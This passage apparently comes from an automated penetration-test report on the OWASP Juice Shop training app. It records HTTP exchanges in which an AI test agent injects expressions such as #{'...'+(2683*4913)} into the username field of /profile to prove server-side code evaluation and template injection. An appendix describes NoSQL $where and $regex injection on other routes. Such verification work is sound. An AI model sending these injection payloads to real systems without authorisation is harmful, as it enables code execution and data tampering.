Compared with the normal request in step 46: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{1115+5986/*vrfc80dbf29*/⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 55** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5120 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 47: same status 200; the answer differs (5112 → 5120 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦7101⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 58** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 46: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{1115*5985/*vrfc80dbf29*/⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 59** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5123 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 47: same status 200; the answer differs (5112 → 5123 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦6673275⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" m
[…] excerpt; full record in HAR
```

**Attack · step 60** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 46: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{1115+5985/*vrfc80dbf29*/⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 61** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5120 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 47: same status 200; the answer differs (5112 → 5120 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦7100⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 62** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 46: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{1115*5986/*vrfc80dbf29*/⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 63** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5123 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 47: same status 200; the answer differs (5112 → 5123 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦6674390⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" m
[…] excerpt; full record in HAR
```

**Attack · step 64** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 46: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{1115+5986/*vrfc80dbf29*/⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 65** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5120 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 47: same status 200; the answer differs (5112 → 5120 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦7101⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5112 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5123 B · 200, 5120 B

the agent said: "Username field stored as #{code} is evaluated with eval() server-side when GET /profile is rendered, allowing arbitrary JS arithmetic execution as proof of code execution."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-050-exchanges.json`, `evidence/T-050-poc.har`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-3.png`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-explanation-2.png` · [test details](#details-t-050)

### Template injection

<a id="t-035"></a>
#### 🟥 T-035 · Input compiled as template source — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-1336 · injection | not-reviewed | 2026-12-21 22:33 UTC | [F-035](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-035) | 1 open evidence issue |

**What the test showed:** Template injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 41, 51: 302; baseline input, read with /profile, steps 42, 52: 200; true condition, steps 43, 47, 53, 57: 302, the same answer; true condition, read with /profile, steps 44, 48, 54, 58: its result returned; false condition, steps 45, 49, 55, 59: 302, the same answer; false condition, read with /profile, steps 46, 50, 56, 60: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5132 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5130 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5132 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5130 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 200, 5135 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| 18 | `GET /profile` | account-1 | 200, 5133 bytes |
| 19 | `POST /profile` | account-1 | 302, 30 bytes |
| 20 | `GET /profile` | account-1 | 500, 1044 bytes |
| 21 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-035-input-compiled-as-template-source-http-1.png](evidence/T-035-input-compiled-as-template-source-http-1.png)

![Evidence image evidence/T-035-input-compiled-as-template-source-http-2.png](evidence/T-035-input-compiled-as-template-source-http-2.png)

![Evidence image evidence/T-035-input-compiled-as-template-source-explanation-1.png](evidence/T-035-input-compiled-as-template-source-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-035-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59, 60.

```text
Test agent's account: Attacker gains server-side JavaScript code execution: a value submitted in the username field (e.g. "#{'vrfa619f396'+(2683*4913)}") is evaluated on the server and the arithmetic result is reflected back in the profile page, proving the template engine executes attacker-controlled expressions rather than treating input as literal text.
```

**Normal request · step 41** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline: set username to a plain, non-expression string
```

```http
POST /profile HTTP/1.1

{"username":"vrfa619f396testuser"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 42** · `GET /profile` as account-1 → 200, 5128 bytes

```text
Test agent: Baseline: GET profile reflects plain username unchanged
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**Attack · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Submit username containing JS expression #{'vrfa619f396'+(2683*4913)}
⟦"username":"#{'vrfa619f396'+(2683*4913)}"⟧: Raw JS expression injected via username field
```

```http
POST /profile HTTP/1.1

{⟦"username":"#{'vrfa619f396'+(2683*4913)}"⟧}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 44** · `GET /profile` as account-1 → 200, 5136 bytes

```text
Test agent: GET profile shows computed product 13181579 in username
Verifier's observation: its result returned
⟦vrfa619f39613181579⟧: Server-computed product proving evaluation
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦vrfa619f39613181579⟧
```

**Attack · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Submit second expression with addition instead of multiplication
```

```http
POST /profile HTTP/1.1

{"username":"#{'vrfa619f396'+(2683+4913)}"}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 46** · `GET /profile` as account-1 → 200, 5132 bytes

```text
Test agent: GET profile shows different computed sum 7596, confirming real evaluation
Verifier's observation: its result returned
⟦vrfa619f3967596⟧: Different computed sum rules out coincidence
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦vrfa619f3967596⟧
```

**Normal request · step 51** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦vrfa619f396testuser⟧"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 52** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5128 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 47** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfa619f396'⟦+(2683*4914)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 48** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5136 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 42: same status 200; the answer differs (5128 → 5136 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]t: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfa619f396⟦13184262⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 49** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfa619f396'⟦+(2683+4914)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 50** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 42: same status 200; the answer differs (5128 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]t: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfa619f396⟦7597⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 53** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfa619f396'⟦+(2683*4913)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 54** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5136 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 42: same status 200; the answer differs (5128 → 5136 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]t: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfa619f396⟦13181579⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 55** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfa619f396'⟦+(2683+4913)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 42: same status 200; the answer differs (5128 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]t: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfa619f396⟦7596⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 57** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfa619f396'⟦+(2683*4914)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5136 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 42: same status 200; the answer differs (5128 → 5136 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]t: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfa619f396⟦13184262⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 59** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
Compared with the normal request in step 41: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/json

⟦{⟧"username":"⟦#{⟧'vrfa619f396'⟦+(2683+4914)⟧}"}

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 60** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 42: same status 200; the answer differs (5128 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]t: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrfa619f396⟦7597⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5128 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5136 B · 200, 5132 B

the agent said: "username field is eval'd server-side when matching #{...}; a JS expression stored via POST /profile is executed and reflected in GET /profile, proving code-evaluation injection"
```

</details>

Cross-run key `routes/userprofile.ts|CWE-1336` · files: `evidence/T-035-exchanges.json`, `evidence/T-035-poc.har`, `evidence/T-035-input-compiled-as-template-source-http-1.png`, `evidence/T-035-input-compiled-as-template-source-http-2.png`, `evidence/T-035-input-compiled-as-template-source-explanation-1.png` · [test details](#details-t-035)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-034"></a>
<details>
<summary>T-034: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/track-order/:id
  hypothesis: The :id param is concatenated unsanitized into a $where JS predicate, allowing injection that returns
    multiple orders regardless of orderId.
- step: 16
  path: /rest/track-order/:id
  hypothesis: Injecting a boolean predicate into the id for a real orderId controls whether that order record is
    returned, proving the $where predicate is attacker-controlled.
```

**Test agent's explanation** (not proof)

```text
The id path param for GET /rest/track-order/:id is concatenated unsanitized into a MongoDB $where JS predicate. Injecting a closing quote plus a boolean JS expression into id for a known orderId controlled whether the order record was returned: true-predicate variants consistently returned the full order (totalPrice 8.96 present, length 351) and false-predicate variants suppressed it (length 98, no totalPrice field), across two repeated baseline/true/false/true2/false2 cycles. This demonstrates attacker-controlled boolean logic injected into the server-side $where predicate, matching the CWE-943 finding.
```

**Other observations** (not verified)

```text
The vulnerable route is reachable without authentication; truncation to 60 chars still allows short boolean predicates to be injected.
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-062"></a>
<details>
<summary>T-062: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 12
  path: /rest/products/reviews
  hypothesis: Sending an operator object as id in PATCH /rest/products/reviews matches reviews via NoSQL operator
    and updates another author's review message, proving missing ownership check.
```

**Test agent's explanation** (not proof)

```text
The engine-error control probe on the 'id' JSON input of PATCH /rest/products/reviews confirmed a NoSQL injection primitive: a syntactically-broken $regex operator caused a backend engine error (500), while its balanced counterpart executed without error (200), and this held across two repetitions. This matches the finding's mechanism (routes/updateProductReviews.ts:18): req.body.id is used unvalidated as the _id filter with multi:true and no ownership/type check, allowing operator objects (e.g. $regex/$ne) to bypass the intended single-document, owner-scoped match. The Verifier's accepted plan_test reported proof_ready (holds) over steps 5-10.
```

**Other observations** (not verified)

```text
A follow-up $in/$nin boolean-difference attempt (steps 12-32) did not show a content-level difference because the observed field (review list body) did not change length between true/false conditions on these particular sample ids, so that experiment alone is inconclusive and is not used as proof.
The confirmed finding rests on the engine-error control-character probe, which independently demonstrates that operator objects reach the MongoDB query engine unsanitized, consistent with the missing ownership/type check described in the finding.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
